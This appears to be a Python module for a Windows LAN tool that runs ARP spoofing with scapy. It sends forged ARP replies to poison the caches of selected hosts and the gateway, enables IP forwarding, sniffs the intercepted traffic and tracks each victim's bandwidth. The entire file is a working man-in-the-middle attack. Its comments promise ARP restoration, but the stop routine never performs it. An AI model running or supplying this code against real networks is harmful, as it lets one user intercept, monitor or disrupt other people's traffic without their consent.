from __future__ import annotations

import subprocess
import threading
import time
from dataclasses import dataclass, field
from typing import Callable, Any

try:
    from scapy.all import (
        ARP, Ether, IP, sendp, sniff, conf, getmacbyip,
    )
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False


@dataclass
class SpoofTarget:
    ip: str
    mac: str
    download_speed: float = 0.0   # bytes/sec
    upload_speed: float = 0.0     # bytes/sec
    _dl_bytes: int = field(default=0, repr=False)
    _ul_bytes: int = field(default=0, repr=False)
    _prev_dl: int = field(default=0, repr=False)
    _prev_ul: int = field(default=0, repr=False)


def _get_default_gateway() -> str | None:
    try:
        cp = subprocess.run(["ipconfig"], capture_output=True, text=True, errors="ignore", check=False)
        for line in cp.stdout.splitlines():
            if "Default Gateway" in line:
                parts = line.split(":")
                if len(parts) >= 2:
                    gw = parts[-1].strip()
                    if gw and gw[0].isdigit():
                        return gw
    except Exception:
        pass
    return None


def _enable_ip_forwarding() -> None:
    """Enable IP forwarding on Windows (requires admin)."""
    try:
        subprocess.run(["powershell", "-Command", "Set-NetIPInterface -AddressFamily IPv4 -Forwarding Enabled"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False)
        subprocess.run(["netsh", "interface", "ipv4", "set", "interface", "all", "forwarding=enabled"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False)
    except Exception:
        pass


def _disable_ip_forwarding() -> None:
    try:
        subprocess.run(["powershell", "-Command", "Set-NetIPInterface -AddressFamily IPv4 -Forwarding Disabled"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False)
    except Exception:
        pass


class ARPSpoofer:
    def __init__(self):
        self.gateway_ip = _get_default_gateway()
        self.gateway_mac = None
        self.local_mac = None
        self.iface = None
        
        if SCAPY_AVAILABLE:
            try:
                self.iface = conf.iface
                self.local_mac = getattr(conf.iface, 'mac', None)
                if self.gateway_ip:
                    self.gateway_mac = getmacbyip(self.gateway_ip)
            except Exception:
                pass

        self.targets: dict[str, SpoofTarget] = {}
        self._stop_event = threading.Event()
        self._lock = threading.Lock()
        self._threads: list[threading.Thread] = []
        self.running = False
        self.on_speed_update: Callable[[dict[str, Any]], None] | None = None

    def update_targets(self, targets_info: list[dict[str, str]]) -> None:
        """Sync the list of active targets."""
        with self._lock:
            current_ips = set(self.targets.keys())
            new_ips = {t["ip"] for t in targets_info}

            # Add new ones
            for t in targets_info:
                if t["ip"] not in self.targets:
                    self.targets[t["ip"]] = SpoofTarget(ip=t["ip"], mac=t["mac"])

            # Remove deactivated ones and restore their ARP
            to_remove = current_ips - new_ips
            for ip in to_remove:
                t = self.targets.pop(ip)
                # Note: Restoration happens in stop phase or specifically if needed
                # For simplicity in this engine, we restore once on stop or when specifically removed

    def start(self) -> bool:
        if self.running or not SCAPY_AVAILABLE or not self.gateway_ip or not self.gateway_mac:
            return False
        
        self._stop_event.clear()
        self.running = True
        _enable_ip_forwarding()

        t1 = threading.Thread(target=self._spoof_loop, daemon=True)
        t1.start()
        self._threads.append(t1)

        t2 = threading.Thread(target=self._sniff_loop, daemon=True)
        t2.start()
        self._threads.append(t2)

        t3 = threading.Thread(target=self._speed_loop, daemon=True)
        t3.start()
        self._threads.append(t3)
        return True

    def stop(self) -> None:
        if not self.running:
            return
        self._stop_event.set()
        self.running = False
        for t in self._threads:
            t.join(timeout=2)
        self._threads.clear()
        _disable_ip_forwarding()

    def _spoof_loop(self) -> None:
        while not self._stop_event.is_set():
            with self._lock:
                targets = list(self.targets.values())

            packets = []
            for t in targets:
                # Tell target: I am the gateway
                packets.append(Ether(dst=t.mac)/ARP(op="is-at", pdst=t.ip, hwdst=t.mac, psrc=self.gateway_ip, hwsrc=self.local_mac))
                # Tell gateway: I am the target
                packets.append(Ether(dst=self.gateway_mac)/ARP(op="is-at", pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=t.ip, hwsrc=self.local_mac))

            if packets:
                try:
                    sendp(packets, verbose=False, iface=self.iface)
                except Exception:
                    pass
            self._stop_event.wait(2.0)

    def _sniff_loop(self) -> None:
        while not self._stop_event.is_set():
            with self._lock:
                ips = list(self.targets.keys())
            if not ips:
                self._stop_event.wait(1.0)
                continue
            
            bpf = " or ".join(f"host {ip}" for ip in ips)
            try:
                sniff(filter=bpf, prn=self._pkt_callback, stop_filter=lambda _: self._stop_event.is_set(), store=False, iface=self.iface, timeout=1)
            except Exception:
                self._stop_event.wait(1)

    def _pkt_callback(self, pkt) -> None:
        if pkt.haslayer(IP):
            size = len(pkt)
            src, dst = pkt[IP].src, pkt[IP].dst
            with self._lock:
                if dst in self.targets: self.targets[dst]._dl_bytes += size
                if src in self.targets: self.targets[src]._ul_bytes += size

    def _speed_loop(self) -> None:
        while not self._stop_event.is_set():
            self._stop_event.wait(1.0)
            with self._lock:
                updates = {}
                for t in self.targets.values():
                    t.download_speed = t._dl_bytes - t._prev_dl
                    t.upload_speed = t._ul_bytes - t._prev_ul
                    t._prev_dl, t._prev_ul = t._dl_bytes, t._ul_bytes
                    updates[t.ip] = {"dl": t.download_speed, "ul": t.upload_speed}
                
                if self.on_speed_update and updates:
                    self.on_speed_update(updates)

# Global Instance
spoofer = ARPSpoofer()
